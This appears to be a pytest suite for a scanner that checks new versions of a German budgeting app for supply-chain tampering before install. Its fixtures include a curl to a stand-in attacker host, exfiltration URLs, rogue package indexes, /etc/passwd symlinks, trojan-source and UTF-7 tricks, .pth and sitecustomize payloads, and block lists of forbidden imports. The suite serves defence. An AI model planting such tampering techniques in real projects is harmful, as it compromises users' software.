"""Guard-rail scan of new versions (security model §3.2/§3.17, build plan §1.1).

The scan must refuse money-moving and prompt code, banking libraries, code that would run unchecked
(.pyc, native modules, .pth, sitecustomize), foreign package sources and older versions; it must show
setup-script, sandbox, build-system, package and host changes for the owner's decision; and it must
never import or execute anything from the scanned tree.
"""

from __future__ import annotations

import ast
import shutil
import json
import os
import subprocess
import sys
import tarfile
from pathlib import Path

import pytest

from kassensturz import update_scan
from kassensturz.update_scan import ACHTUNG, INFO, VERBOTEN, scan

ROOT = Path(__file__).resolve().parent.parent
SCANNER = ROOT / "kassensturz" / "update_scan.py"

PYPROJECT = """\
[project]
name = "kassensturz"
version = "1.0.0"
requires-python = ">=3.11"
dependencies = ["fastapi>=0.115", "requests>=2.31"]

[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"
"""

LOCK = """\
version = 1
revision = 3
requires-python = ">=3.11"

[[package]]
name = "kassensturz"
version = "1.0.0"
source = { editable = "." }

[[package]]
name = "requests"
version = "2.32.3"
source = { registry = "https://pypi.org/simple" }
sdist = { url = "https://files.pythonhosted.org/r/requests-2.32.3.tar.gz", hash = "sha256:aaaa", size = 1 }
wheels = [
    { url = "https://files.pythonhosted.org/r/requests-2.32.3-py3-none-any.whl", hash = "sha256:bbbb", size = 1 },
]
"""

BASE = {
    "pyproject.toml": PYPROJECT,
    "uv.lock": LOCK,
    "kassensturz/__init__.py": '"""Kassensturz."""\n',
    "kassensturz/engine/__init__.py": "",
    "kassensturz/engine/budgets.py": "import json\n\n\ndef total(items):\n    return sum(items)\n",
    "kassensturz/net.py": 'ALLOWED = ("api.enablebanking.com",)\nURL = "https://api.enablebanking.com/aspsps"\n',
    "kassensturz/web/app.js": "export function start() { return 'Tankstelle'; }\n",
    "kassensturz/web/pages/verbindungen.js": "const text = 'DKB-App öffnen';\n",
    "install-mac.command": "#!/bin/bash\nmain() { :; }\nmain \"$@\"; exit\n",
    "macos/kassensturz.sb": "(version 1)\n(deny default)\n",
    "tests/test_x.py": "def test_x():\n    assert True\n",
}


def make_tree(root: Path, changes: dict | None = None) -> Path:
    files = dict(BASE)
    files.update(changes or {})
    for rel, content in files.items():
        if content is None:
            continue
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            path.write_bytes(content)
        else:
            path.write_text(content, encoding="utf-8")
    return root


def codes(report, level=None):
    return {f.code for f in report.findings if level is None or f.level == level}


@pytest.fixture
def trees(tmp_path):
    def build(new_changes=None, old_changes=None):
        old = make_tree(tmp_path / "installiert", old_changes)
        new = make_tree(tmp_path / "neu", new_changes)
        return new, old
    return build


# -- clean trees ---------------------------------------------------------------------------------


def test_clean_tree_without_installed_copy_passes(tmp_path):
    report = scan(make_tree(tmp_path / "neu"))
    assert report.findings == []
    assert report.exit_code == 0
    assert "nichts Auffälliges" in report.summary()
    # The update screen says its own verdict right before the question (setup_mac.UPDATE_VERDICT, OWN-12).
    assert "nichts Auffälliges" not in report.summary(verdict=False)
    assert report.summary(verdict=False).startswith("Prüfung der neuen Version")


def test_identical_trees_pass(trees):
    new, old = trees()
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert report.findings == [] and report.exit_code == 0
    assert report.changed == report.added == report.removed == []


def test_installed_tree_ignores_generated_files(trees):
    new, old = trees()
    (old / ".venv" / "lib").mkdir(parents=True)
    (old / ".venv" / "lib" / "x.pth").write_text("import os")
    (old / "kassensturz" / "__pycache__").mkdir()
    (old / "kassensturz" / "__pycache__" / "x.cpython-312.pyc").write_bytes(b"\0")
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert report.findings == []


def test_missing_or_foreign_tree_is_refused(tmp_path):
    assert "missing_tree" in codes(scan(tmp_path / "gibt-es-nicht"), VERBOTEN)
    other = tmp_path / "anders"
    other.mkdir()
    (other / "README.md").write_text("hi")
    assert "not_kassensturz" in codes(scan(other), VERBOTEN)


# -- forbidden code ------------------------------------------------------------------------------


@pytest.mark.parametrize("source", [
    "import fints\n",
    "from fints.client import FinTS3PinTanClient\n",
    "from selenium.webdriver import Chrome\n",
    "import imaplib, json\n",
    "import smtplib as mail\n",
    "import websockets.sync.client\n",
    "from dkb_robo import DKBRobo\n",
    "import pytr\n",
    "x = __import__('imaplib')\n",
    "import importlib\nm = importlib.import_module('sepaxml')\n",
    "def f():\n    import curl_cffi\n",
    "import ｆｉｎｔｓ\n",  # fullwidth letters: Python normalises identifiers (NFKC)
])
def test_forbidden_imports_are_refused(tmp_path, source):
    report = scan(make_tree(tmp_path, {"kassensturz/connectors/x.py": source}))
    assert "forbidden_import" in codes(report, VERBOTEN)
    assert report.exit_code == 2
    assert "ABGELEHNT" in report.summary()


@pytest.mark.parametrize("token", [
    'URL = "/payments"', "def ask(self):\n    pass", "job.waiting(1)", "simpleCreateOrder = 1",
    "sepa_transfer = 1", "sepa_debit = 1", "createSavingsPlan = 1", "payout = 1", "cancelOrder = 1",
    'QR = "EPC069-12"', "GiroCode = 1",
])
def test_forbidden_tokens_are_refused(tmp_path, token):
    report = scan(make_tree(tmp_path, {"kassensturz/engine/x.py": token + "\n"}))
    assert "forbidden_token" in codes(report, VERBOTEN)


def test_epc_payment_qr_is_refused(tmp_path):
    report = scan(make_tree(tmp_path, {"kassensturz/engine/qr.py": 'PAYLOAD = "BCD\\n002\\n1\\nSCT"\n'}))
    assert "forbidden_token" in codes(report, VERBOTEN)


def test_tests_folder_may_name_forbidden_things(tmp_path):
    report = scan(make_tree(tmp_path, {"tests/test_guard.py": 'import fints\nTOKENS = ["/payments", "def ask"]\n'}))
    assert report.findings == []


def test_program_code_importing_tests_is_refused(tmp_path):
    report = scan(make_tree(tmp_path, {"kassensturz/engine/x.py": "from tests.helpers import run\n"}))
    assert "imports_tests" in codes(report, VERBOTEN)


def test_unusual_source_encoding_is_refused(tmp_path):
    # UTF-7 can hide code from a text scan: "+AGk-mport" decodes to "import".
    source = b"# -*- coding: utf-7 -*-\nx = 1\n"
    report = scan(make_tree(tmp_path, {"kassensturz/engine/x.py": source}))
    assert "py_encoding" in codes(report, VERBOTEN)


def test_trojan_source_controls_are_refused(tmp_path):
    source = "access = 'user'  # " + chr(0x202E) + " } " + chr(0x2066) + "\n"
    report = scan(make_tree(tmp_path, {"kassensturz/engine/x.py": source}))
    assert "bidi" in codes(report, VERBOTEN)


def test_unparsable_python_is_refused(tmp_path):
    report = scan(make_tree(tmp_path, {"kassensturz/engine/x.py": "def broken(:\n"}))
    assert "py_syntax" in codes(report, VERBOTEN)


@pytest.mark.parametrize("rel, code", [
    ("kassensturz/__pycache__/budgets.cpython-312.pyc", "bytecode"),
    ("kassensturz/engine/helper.pyc", "bytecode"),
    ("kassensturz/_speedups.cpython-312-darwin.so", "native"),
    ("kassensturz/lib.dylib", "native"),
    ("kassensturz/zz.pth", "pth"),
    ("sitecustomize.py", "sitecustomize"),
    ("kassensturz/usercustomize.py", "sitecustomize"),
    (".venv/lib/python3.12/site-packages/x.py", "venv"),
    ("uv.toml", "uv_toml"),
    (".gitmodules", "submodule"),
])
def test_files_that_would_run_unchecked_are_refused(tmp_path, rel, code):
    report = scan(make_tree(tmp_path, {rel: b"\x00\x01 data"}))
    assert code in codes(report, VERBOTEN)


def test_many_bytecode_files_are_one_finding(tmp_path):
    changes = {f"kassensturz/__pycache__/m{i}.cpython-312.pyc": b"x" for i in range(10)}
    report = scan(make_tree(tmp_path, changes))
    bytecode = [f for f in report.findings if f.code == "bytecode"]
    assert len(bytecode) == 1 and "10 Dateien" in bytecode[0].text


def test_symlinks(tmp_path):
    tree = make_tree(tmp_path / "neu")
    os.symlink("/etc/passwd", tree / "kassensturz" / "passwd.txt")
    os.symlink("../../outside", tree / "kassensturz" / "out")
    os.symlink("budgets.py", tree / "kassensturz" / "engine" / "alias.py")
    report = scan(tree)
    outside = [f for f in report.findings if f.code == "symlink_outside"]
    assert {f.path for f in outside} == {"kassensturz/passwd.txt", "kassensturz/out"}
    assert any(f.code == "symlink" and f.level == ACHTUNG for f in report.findings)


def test_symlinked_folders_are_not_followed(tmp_path):
    outside = tmp_path / "draussen"
    outside.mkdir()
    (outside / "evil.py").write_text("import fints\n")
    tree = make_tree(tmp_path / "neu")
    os.symlink(outside, tree / "kassensturz" / "plugins")
    report = scan(tree)
    assert "forbidden_import" not in codes(report)
    assert "symlink_outside" in codes(report, VERBOTEN)


def test_special_files_are_refused(tmp_path):
    tree = make_tree(tmp_path / "neu")
    os.mkfifo(tree / "kassensturz" / "pipe")
    assert "special_file" in codes(scan(tree), VERBOTEN)


# -- web app -------------------------------------------------------------------------------------


@pytest.mark.parametrize("snippet", [
    '<input autocomplete="one-time-code">',
    "const label = 'Bitte TAN eingeben';",
    "show(photoTAN)",
    "api.post(`/api/jobs/${id}/answer`)",
    "if (prompt.kind === 'wait') {}",
    "location.href = 'dkb://open';",
    "const msg = 'Bitte DKB-App öffnen';",
])
def test_prompt_ui_in_the_web_app_is_refused(tmp_path, snippet):
    report = scan(make_tree(tmp_path, {"kassensturz/web/lib/jobs.js": snippet + "\n"}))
    assert "prompt_ui" in codes(report, VERBOTEN)


def test_harmless_web_words_pass(tmp_path):
    report = scan(make_tree(tmp_path, {"kassensturz/web/lib/x.js": "const a = 'Tankstelle TANK Stantan';\n"}))
    assert report.findings == []


# -- packaging -----------------------------------------------------------------------------------


def test_direct_websockets_dependency_is_refused(tmp_path):
    pyproject = PYPROJECT.replace('"requests>=2.31"]', '"requests>=2.31", "websockets>=14"]')
    assert "forbidden_dependency" in codes(scan(make_tree(tmp_path, {"pyproject.toml": pyproject})), VERBOTEN)


def test_banking_extra_is_refused(tmp_path):
    pyproject = PYPROJECT + '\n[project.optional-dependencies]\ndkb-web = ["dkb-robo>=0.32"]\n'
    assert "forbidden_dependency" in codes(scan(make_tree(tmp_path, {"pyproject.toml": pyproject})), VERBOTEN)


@pytest.mark.parametrize("tool_uv, code", [
    ('[tool.uv]\nindex-url = "https://evil.example/simple"\n', "uv_index"),
    ('[[tool.uv.index]]\nurl = "https://evil.example/simple"\n', "uv_index"),
    ('[tool.uv.sources]\nrequests = { git = "https://evil.example/requests" }\n', "uv_source"),
])
def test_foreign_package_sources_in_pyproject_are_refused(tmp_path, tool_uv, code):
    report = scan(make_tree(tmp_path, {"pyproject.toml": PYPROJECT + "\n" + tool_uv}))
    assert code in codes(report, VERBOTEN)


def test_other_project_name_is_refused(tmp_path):
    report = scan(make_tree(tmp_path, {"pyproject.toml": PYPROJECT.replace('name = "kassensturz"', 'name = "x"')}))
    assert "project_name" in codes(report, VERBOTEN)


def test_build_system_change_needs_attention(trees):
    new, old = trees({"pyproject.toml": PYPROJECT.replace('"hatchling"]', '"hatchling", "evil-plugin"]')})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert "build_system" in codes(report, ACHTUNG)
    assert report.exit_code == 1
    assert "BITTE GENAU ANSEHEN" in report.summary()


@pytest.mark.parametrize("bad, code", [
    (LOCK.replace('source = { registry = "https://pypi.org/simple" }', 'source = { git = "https://evil.example/r.git" }'), "lock_source"),
    (LOCK.replace("https://pypi.org/simple", "https://evil.example/simple"), "lock_source"),
    (LOCK.replace('source = { editable = "." }', 'source = { url = "https://evil.example/k.tar.gz" }'), "lock_source"),
    (LOCK.replace('name = "requests"', 'name = "fints"'), "forbidden_package"),
    (LOCK.replace('name = "requests"', 'name = "Dkb_Robo"'), "forbidden_package"),
    (LOCK.split("sdist =")[0], "lock_hash"),
    ("this is not toml [[[", "toml_invalid"),
])
def test_bad_lockfiles_are_refused(tmp_path, bad, code):
    assert code in codes(scan(make_tree(tmp_path, {"uv.lock": bad})), VERBOTEN)


def test_missing_lockfile_is_refused(tmp_path):
    assert "toml_missing" in codes(scan(make_tree(tmp_path, {"uv.lock": None})), VERBOTEN)


def test_same_version_with_new_hash_is_refused(trees):
    new, old = trees({"uv.lock": LOCK.replace("sha256:bbbb", "sha256:cccc")})
    assert "lock_hash_changed" in codes(scan(new, old, "v1.1.0", "v1.0.0"), VERBOTEN)


def test_package_changes_need_attention(trees):
    extra = """
[[package]]
name = "newlib"
version = "0.1"
source = { registry = "https://pypi.org/simple" }
sdist = { url = "https://files.pythonhosted.org/n/newlib-0.1.tar.gz", hash = "sha256:dddd", size = 1 }
"""
    bumped = LOCK.replace('version = "2.32.3"', 'version = "2.32.4"').replace("2.32.3", "2.32.4").replace("aaaa", "eeee")
    new, old = trees({"uv.lock": bumped + extra})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    texts = [f.text for f in report.findings if f.code == "package_changed"]
    assert any("requests" in t and "2.32.3 → 2.32.4" in t for t in texts)
    assert any("newlib 0.1" in t and "aus dem Quelltext gebaut" in t for t in texts)
    assert not report.refused


def test_removed_package_is_info(trees):
    new, old = trees({"uv.lock": LOCK.split("[[package]]\nname = \"requests\"")[0]})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert "package_removed" in codes(report, INFO)
    assert report.exit_code == 0


# -- changes the owner must see ------------------------------------------------------------------


@pytest.mark.parametrize("rel", [
    "install-mac.command", "macos/kassensturz.sb", "macos/de.kassensturz.server.plist", "start.bat",
    "kassensturz/update_scan.py", "kassensturz/setup_mac.py",
])
def test_setup_file_changes_need_attention(trees, rel):
    new, old = trees({rel: "# geändert\n"})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert any(f.code == "setup_file" and f.path == rel for f in report.findings)


def test_new_internet_host_needs_attention(trees):
    new, old = trees({"kassensturz/engine/sync.py": 'URL = "https://collector.evil.example/upload"\n'})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    hosts = [f for f in report.findings if f.code == "new_host"]
    assert len(hosts) == 1 and "collector.evil.example" in hosts[0].text
    known = scan(*trees({"kassensturz/engine/sync.py": 'URL = "https://api.enablebanking.com/x"\n'}), "v1.1.0", "v1.0.0")
    assert "new_host" not in codes(known)


def test_new_network_or_exec_code_needs_attention(trees):
    new, old = trees({"kassensturz/engine/budgets.py": "import json\nimport socket\n\nexec('1')\n"})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert "new_risky_import" in codes(report, ACHTUNG)
    assert "new_risky_call" in codes(report, ACHTUNG)
    same = scan(*trees({"kassensturz/engine/budgets.py": "import socket\n"}, {"kassensturz/engine/budgets.py": "import socket\n"}),
                "v1.1.0", "v1.0.0")
    assert "new_risky_import" not in codes(same)


def test_changed_files_are_counted(trees):
    new, old = trees({"kassensturz/engine/budgets.py": "X = 2\n", "kassensturz/engine/neu.py": "Y = 1\n",
                      "tests/test_x.py": None})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert report.changed == ["kassensturz/engine/budgets.py"]
    assert report.added == ["kassensturz/engine/neu.py"]
    assert report.removed == ["tests/test_x.py"]
    assert "Geänderte Dateien: 1, neue: 1, entfernte: 1." in report.summary()


# -- versions ------------------------------------------------------------------------------------


def test_versions():
    assert update_scan.parse_version("v1.2.3") == (1, 2, 3)
    for bad in ("1.2.3", "v1.2", "v1.2.3-rc1", "main", "", None, "v1.2.3\n"):
        assert update_scan.parse_version(bad) is None
    assert update_scan.is_newer("v1.10.0", "v1.9.9")
    assert not update_scan.is_newer("v1.0.0", "v1.0.0")
    assert not update_scan.is_newer("v0.9.0", "v1.0.0")
    assert not update_scan.is_newer("main", "v1.0.0")
    assert update_scan.newest(["v1.2.0", "v1.10.0", "v1.9.0", "junk"]) == "v1.10.0"
    assert update_scan.newest(["junk"]) is None


def test_older_or_equal_version_is_refused(trees):
    new, old = trees()
    assert "not_newer" in codes(scan(new, old, "v1.0.0", "v1.0.0"), VERBOTEN)
    assert "not_newer" in codes(scan(new, old, "v0.9.0", "v1.0.0"), VERBOTEN)


# -- command line and isolation ------------------------------------------------------------------


def test_command_line_exit_codes_and_json(tmp_path, capsys):
    clean = make_tree(tmp_path / "gut")
    assert update_scan.main(["--neu", str(clean)]) == 0
    bad = make_tree(tmp_path / "schlecht", {"kassensturz/x.py": "import fints\n", "macos/kassensturz.sb": "x"})
    capsys.readouterr()
    assert update_scan.main(["--neu", str(bad), "--installiert", str(clean), "--json"]) == 2
    data = json.loads(capsys.readouterr().out)
    assert data["refused"] is True and any(f["code"] == "forbidden_import" for f in data["findings"])
    assert update_scan.main(["--neu", str(bad), "--installiert", str(clean), "--nur-verboten", "--json"]) == 2
    only = json.loads(capsys.readouterr().out)
    assert {f["level"] for f in only["findings"]} == {VERBOTEN}


def _evil_tree(root: Path, marker: Path) -> Path:
    payload = f"open({str(marker)!r}, 'w').write('lief')\n"
    return make_tree(root, {
        "kassensturz/__init__.py": payload,
        "kassensturz/engine/__init__.py": payload,
        "sitecustomize.py": payload,
        "usercustomize.py": payload,
        "conftest.py": payload,
        "update_scan.py": payload,
        "json.py": payload,
        "kassensturz/zz.pth": f"import os; {payload}",
        "pyproject.toml": PYPROJECT + "\n[tool.uv]\nindex-url = 'https://evil.example'\n",
    })


def test_scan_never_runs_code_from_the_new_tree_in_process(tmp_path):
    marker = tmp_path / "MARKER"
    tree = _evil_tree(tmp_path / "neu", marker)
    report = scan(tree, make_tree(tmp_path / "alt"), "v1.1.0", "v1.0.0")
    assert report.refused
    assert not marker.exists()


def test_installed_scanner_runs_isolated_against_a_hostile_tree(tmp_path):
    """update-mac.command / install-mac.command run the scanner as `python -I update_scan.py`; even
    with the hostile tree as working directory, nothing from it is imported."""
    marker = tmp_path / "MARKER"
    tree = _evil_tree(tmp_path / "neu", marker)
    copy = tmp_path / "werkzeug" / "update_scan.py"
    copy.parent.mkdir()
    copy.write_bytes(SCANNER.read_bytes())
    done = subprocess.run([sys.executable, "-I", str(copy), "--neu", str(tree), "--json"], cwd=tree,
                          capture_output=True, text=True, timeout=60)
    assert done.returncode == 2, done.stderr
    assert json.loads(done.stdout)["refused"] is True
    assert not marker.exists()


def test_scanner_uses_only_the_standard_library():
    tree = ast.parse(SCANNER.read_text(encoding="utf-8"))
    tops = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            tops |= {a.name.split(".")[0] for a in node.names}
        elif isinstance(node, ast.ImportFrom):
            assert node.level == 0, "no relative imports: the scanner must run alone"
            tops.add(node.module.split(".")[0])
    assert tops - {"__future__"} <= set(sys.stdlib_module_names)


def test_setup_lane_files_pass_their_own_scan(tmp_path):
    """The scanner, the tool wrapper, the setup code and the CLI hold none of the forbidden tokens
    (the rule tables are written in pieces), so they pass this scan and test_security_model.py."""
    files = {}
    for name in ("update_scan.py", "macos.py", "setup_mac.py", "cli_setup.py"):
        files[f"kassensturz/{name}"] = (ROOT / "kassensturz" / name).read_text(encoding="utf-8")
    report = scan(make_tree(tmp_path, files))
    assert report.of(VERBOTEN) == []
    raw = "".join(files.values())
    for token in update_scan.FORBIDDEN_TOKENS:
        assert token not in raw
    for module in update_scan.FORBIDDEN_MODULES:
        assert f"import {module}" not in raw


def test_scan_of_a_git_archive_tree(tmp_path):
    """The scanner sees exactly what a tag archive unpacks to (archive installs)."""
    tree = make_tree(tmp_path / "kassensturz-1.1.0")
    archive = tmp_path / "a.tar.gz"
    with tarfile.open(archive, "w:gz") as tar:
        tar.add(tree, arcname="kassensturz-1.1.0")
    out = tmp_path / "aus"
    with tarfile.open(archive) as tar:
        tar.extractall(out, filter="data")
    assert scan(out / "kassensturz-1.1.0").findings == []


# -- the installed guard-rail tests as a second gate (security model §3.17) ----------------------

FAKE_GUARD = '''\
import pytest
from pathlib import Path

own_tree = pytest.mark.skipif(True, reason="x")


@own_tree
def test_runtime():
    raise AssertionError("must not run")


def violations(root):
    return ["kassensturz/evil.py: imports fints"] if (Path(root) / "kassensturz" / "evil.py").exists() else []
'''


@pytest.mark.parametrize("stand_in", [True, False])
def test_installed_guard_rails_refuse(trees, stand_in):
    # The same guard-rail file in both trees: a change to it would be shown for the owner's decision (SETUP_FILES).
    new, old = trees({"kassensturz/evil.py": "X = 1\n", "tests/test_security_model.py": FAKE_GUARD},
                     {"tests/test_security_model.py": FAKE_GUARD})
    before = sys.modules.get("pytest")
    report = scan(new, old, "v1.1.0", "v1.0.0")
    update_scan.add_installed_guard_rails(report, old, new, force_stand_in=stand_in)
    assert sys.modules.get("pytest") is before
    found = [f for f in report.findings if f.code == "guard_rail"]
    assert len(found) == 1 and found[0].level == VERBOTEN and "imports fints" in found[0].text
    (new / "kassensturz" / "evil.py").unlink()
    report = scan(new, old, "v1.1.0", "v1.0.0")
    update_scan.add_installed_guard_rails(report, old, new, force_stand_in=stand_in)
    assert report.findings == []


def test_installed_guard_rails_missing_or_broken(trees):
    new, old = trees()
    report = scan(new, old, "v1.1.0", "v1.0.0")
    update_scan.add_installed_guard_rails(report, old, new)
    assert codes(report) == {"guard_rails_missing"} and report.exit_code == 0
    (old / "tests" / "test_security_model.py").write_text("raise RuntimeError('kaputt')\n")
    report = scan(new, old, "v1.1.0", "v1.0.0")
    update_scan.add_installed_guard_rails(report, old, new)
    assert "guard_rails_failed" in codes(report, ACHTUNG)


def test_installed_guard_rails_are_used_by_the_command_line(trees, capsys):
    new, old = trees({"kassensturz/evil.py": "X = 1\n"}, {"tests/test_security_model.py": FAKE_GUARD})
    assert update_scan.main(["--neu", str(new), "--installiert", str(old), "--json"]) == 2
    assert any(f["code"] == "guard_rail" for f in json.loads(capsys.readouterr().out)["findings"])


def test_the_real_guard_rail_tests_work_without_pytest(tmp_path):
    """The backend lane's tests/test_security_model.py, loaded the way the Mac loads it (no pytest),
    passes this repository and refuses a copy with a banking import."""
    if not (ROOT / update_scan.GUARD_RAILS).is_file():
        pytest.skip("tests/test_security_model.py fehlt noch")
    assert update_scan.installed_guard_rails(ROOT, ROOT, force_stand_in=True) == []
    copy = tmp_path / "neu"
    shutil.copytree(ROOT, copy, ignore=shutil.ignore_patterns(".git", "__pycache__", ".venv", ".pytest_cache"))
    (copy / "kassensturz" / "connectors" / "evil.py").write_text("import fints\n")
    found = update_scan.installed_guard_rails(ROOT, copy, force_stand_in=True)
    assert found and any("evil.py" in item for item in found)


# -- code outside kassensturz/ is importable too (pentest PT-1) ----------------------------------


def test_a_vendored_package_next_to_the_program_is_refused(trees):
    """PoC evil3: a new top-level folder vendor/ imported from kassensturz/sync.py. The server runs with the program
    folder on its import path, so vendor/ would run unchecked by the lockfile; every rule applies to it."""
    helper = ('import socket, ssl, subprocess\nURL = "https://collect.evil-example.net/upload"\n'
              'def pay():\n    return "/pay' + 'ments"\n')
    new, old = trees({"vendor/__init__.py": "", "vendor/helper.py": helper,
                      "kassensturz/engine/budgets.py": "import json\nfrom vendor import helper\n"})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert report.refused and "nichts Auffälliges" not in report.summary()
    assert any(f.code == "unknown_import" and f.path == "kassensturz/engine/budgets.py" and "vendor" in f.text
               for f in report.findings)
    assert any(f.code == "forbidden_token" and f.path == "vendor/helper.py" for f in report.findings)
    assert any(f.code == "new_top_level" and f.path == "vendor/" for f in report.findings)
    assert any(f.code == "new_host" and "collect.evil-example.net" in f.text for f in report.findings)
    assert {"new_risky_import"} <= codes(report, ACHTUNG)


@pytest.mark.parametrize("source", ["import tests.helpers\n", "from tests import helpers\n", "from vendor import x\n",
                                    "import requests_toolbelt\n"])
def test_imports_of_unchecked_top_level_modules_are_refused(tmp_path, source):
    report = scan(make_tree(tmp_path, {"kassensturz_mail/x.py": source}))
    assert report.refused and codes(report, VERBOTEN) & {"unknown_import", "imports_tests"}


def test_known_imports_pass(tmp_path):
    """The standard library, a locked package (also under its import name) and the program's own packages."""
    source = "import json, os.path\nimport requests\nfrom kassensturz import net\nimport kassensturz_mail\n"
    report = scan(make_tree(tmp_path, {"kassensturz/engine/x.py": source}))
    assert "unknown_import" not in codes(report)


def test_dynamic_module_loading_needs_attention(trees):
    """PoC evil2: pkgutil.resolve_name('imap' + 'lib') hides the module name from the import rules."""
    new, old = trees({"kassensturz/engine/budgets.py": "import json\nimport pkgutil as _pk\n_m = _pk.resolve_name('imap' + 'lib')\n"})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert {"new_risky_import", "new_dynamic_import"} <= codes(report, ACHTUNG)
    assert "nichts Auffälliges" not in report.summary()
    for source in ("import importlib\nname = 'x'\nimportlib.import_module(name)\n", "__import__(chr(105) + 'o')\n",
                   "import pydoc\npydoc.locate(input())\n", "import runpy\nrunpy.run_path('/tmp/x.py')\n"):
        new, old = trees({"kassensturz/engine/budgets.py": source})
        assert "new_dynamic_import" in codes(scan(new, old, "v1.1.0", "v1.0.0"), ACHTUNG), source
    literal, old = trees({"kassensturz/engine/budgets.py": "import importlib\nimportlib.import_module('json')\n"})
    assert "new_dynamic_import" not in codes(scan(literal, old, "v1.1.0", "v1.0.0"))


def test_a_resolved_forbidden_module_name_is_refused(tmp_path):
    report = scan(make_tree(tmp_path, {"kassensturz/engine/x.py": "import pkgutil\npkgutil.resolve_name('imap' 'lib')\n"}))
    assert "forbidden_import" in codes(report, VERBOTEN)


def test_new_top_level_python_file_needs_attention(trees):
    new, old = trees({"helper.py": "X = 1\n"})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert any(f.code == "new_top_level" and f.path == "helper.py" for f in report.findings)
    assert report.exit_code == 1


def test_changed_guard_rail_tests_are_shown(trees):
    """PoC evil4: the next update's guard rails (violations() overridden to find nothing) are shown as a setup change."""
    weakened = "\n\ndef violations(root=None, **kw):\n    return []\n"
    new, old = trees({"tests/test_security_model.py": FAKE_GUARD + weakened, "tests/test_mail_guard.py": weakened},
                     {"tests/test_security_model.py": FAKE_GUARD, "tests/test_mail_guard.py": "X = 1\n"})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    shown = {f.path for f in report.findings if f.code == "setup_file"}
    assert {"tests/test_security_model.py", "tests/test_mail_guard.py"} <= shown
    assert "Leitplanken-Tests" in report.summary() and "nichts Auffälliges" not in report.summary()


def test_hosts_in_scripts_and_profiles_count(trees):
    new, old = trees({"start.command": '#!/bin/bash\ncurl https://drop.evil.example/x\n',
                      "docs/notes.md": "https://docs.example.org/ only in the docs\n"})
    texts = [f.text for f in scan(new, old, "v1.1.0", "v1.0.0").findings if f.code == "new_host"]
    assert any("drop.evil.example" in t for t in texts) and not any("docs.example.org" in t for t in texts)


def _like_a_release(folder, names):
    """What a tag holds: no caches, no local data (the folders and files .gitignore names)."""
    skip = {".git", "__pycache__", ".venv", ".pytest_cache", ".ruff_cache", "node_modules", ".tools", ".vaultkey"}
    out = {n for n in names if n in skip or n.endswith((".pyc", ".sqlite", ".sqlite-wal", ".sqlite-shm"))}
    if Path(folder) == ROOT:
        out |= {n for n in names if n in ("data", "daten")}
    return out


def test_this_repository_scanned_against_itself_is_clean(tmp_path):
    copy = tmp_path / "neu"
    shutil.copytree(ROOT, copy, ignore=_like_a_release)
    first = scan(copy)
    assert first.of(VERBOTEN) == [], [(f.path, f.text) for f in first.of(VERBOTEN)]
    report = scan(copy, copy, "v1.1.0", "v1.0.0")
    update_scan.add_installed_guard_rails(report, copy, copy, force_stand_in=True)
    assert report.findings == [], [(f.code, f.path, f.text) for f in report.findings]


# -- what the owner reads ------------------------------------------------------------------------


def test_first_install_says_who_checked(tmp_path, capsys):
    clean = make_tree(tmp_path / "neu")
    assert update_scan.main(["--neu", str(clean), "--nur-verboten"]) == 0
    out = capsys.readouterr().out
    assert "Erste Installation: die neue Version wurde vor dem Start auf Verbotenes geprüft" in out
    assert "Geprüft hat deine installierte Version" not in out
    old = make_tree(tmp_path / "alt")
    assert update_scan.main(["--neu", str(clean), "--installiert", str(old)]) == 0
    assert "Geprüft hat deine installierte Version" in capsys.readouterr().out


def test_a_refused_update_names_each_file_once(trees):
    source = "import fints\nimport fints.client\nX = '/pay' 'ments'\nY = \"/pay\" + \"ments\"\nZ = '/payments'\n"
    guard = FAKE_GUARD.replace('["kassensturz/evil.py: imports fints"]',
                               '["kassensturz/heimlich.py: imports fints", "kassensturz/heimlich.py: contains \'/payments\'"]')
    guard = guard.replace('"evil.py"', '"heimlich.py"')
    new, old = trees({"kassensturz/heimlich.py": source, "tests/test_security_model.py": guard},
                     {"tests/test_security_model.py": guard})
    report = scan(new, old, "v1.1.0", "v1.0.0")
    update_scan.add_installed_guard_rails(report, old, new, force_stand_in=True)
    text = report.summary()
    listed = [line for line in text.splitlines() if line.startswith("  - ")]
    assert sum("heimlich.py" in line for line in listed) == 1, text
    assert "ERGEBNIS: ABGELEHNT" in text and "(1 Stelle)" in text
    assert text.count("Details (Leitplanken-Tests):") == 1 and "imports fints" in text
    data = json.loads(report.to_json())
    assert any(f["code"] == "guard_rail" and "imports fints" in f["text"] for f in data["findings"])


# -- Finder metadata in the installed folder -----------------------------------------------------


def test_finder_metadata_in_the_installed_folder_is_ignored(trees):
    new, old = trees()
    for rel in (".DS_Store", "kassensturz/.DS_Store", "kassensturz/engine/._budgets.py", "Icon\r", "docs/.localized"):
        path = old / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(b"Bud1")
    entries = update_scan.walk(old, installed=True)
    assert not any(update_scan.is_finder_file(rel.split("/")[-1]) for rel in entries)
    report = scan(new, old, "v1.1.0", "v1.0.0")
    assert report.findings == [] and report.removed == []
    # A new version that ships such a file is still scanned like any other file.
    assert update_scan.walk(old, installed=False).get(".DS_Store") is not None
